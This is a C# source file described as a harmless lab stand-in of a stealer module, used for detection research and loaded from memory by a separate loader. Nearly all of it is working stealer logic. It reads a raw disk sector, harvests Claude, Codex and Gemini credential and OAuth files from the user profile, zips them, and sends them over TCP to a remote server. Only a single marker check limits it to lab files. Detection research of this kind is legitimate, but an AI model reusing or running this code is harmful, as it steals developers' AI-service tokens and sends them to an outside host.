// Harmless stand-in for the Mops stealer module (detection research only).
// It reads only files that carry the lab marker, reads one sector of C:, and sends the
// result to a sinkholed address. It is downloaded and run from memory by loader.cs.
using System;
using System.IO;
using System.IO.Compression;
using System.Net;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32.SafeHandles;

public static class Module
{
    const string Marker = "LAB-DUMMY";

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern SafeFileHandle CreateFile(string name, uint access, uint share, IntPtr sec, uint disposition, uint flags, IntPtr template);

    static void Log(string s) { Console.WriteLine("[module] " + s); }

    static void RawRead()
    {
        // GENERIC_READ, share read/write, OPEN_EXISTING
        using (var h = CreateFile(@"\\.\C:", 0x80000000, 3, IntPtr.Zero, 3, 0, IntPtr.Zero))
        {
            if (h.IsInvalid) { Log("raw open failed " + Marshal.GetLastWin32Error()); return; }
            using (var f = new FileStream(h, FileAccess.Read))
            {
                var sector = new byte[512];
                Log("raw read " + f.Read(sector, 0, 512) + " bytes (discarded)");
            }
        }
    }

    public static void Run(string server, string id)
    {
        using (new Mutex(false, @"Global\StealerLib"))
        {
            RawRead();
            var home = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
            string[] targets = { @".claude\settings.json", @".codex\auth.json", @".codex\config.toml",
                                 @".gemini\oauth_creds.json", @".gemini\google_accounts.json" };
            var zip = new MemoryStream();
            using (var archive = new ZipArchive(zip, ZipArchiveMode.Create, true))
            {
                foreach (var rel in targets)
                {
                    var path = Path.Combine(home, rel);
                    if (!File.Exists(path)) { Log("missing " + rel); continue; }
                    var text = File.ReadAllText(path);
                    if (!text.Contains(Marker)) { Log("not a lab file, skipped " + rel); continue; }
                    using (var w = new StreamWriter(archive.CreateEntry(rel.Replace('\\', '/')).Open()))
                        w.Write(text);
                    Log("collected " + rel);
                }
            }
            var data = zip.ToArray();
            using (var client = new TcpClient())
            {
                client.Connect(server, 1488);
                var s = client.GetStream();
                var hello = Encoding.ASCII.GetBytes("stealer;" + id + "\n");
                s.Write(hello, 0, hello.Length);
                var len = BitConverter.GetBytes((long)data.Length);
                Array.Reverse(len);
                s.Write(len, 0, 8);
                s.Write(data, 0, data.Length);
                Log("sent " + data.Length + " bytes to 1488");
                Thread.Sleep(500);
            }
        }
    }
}
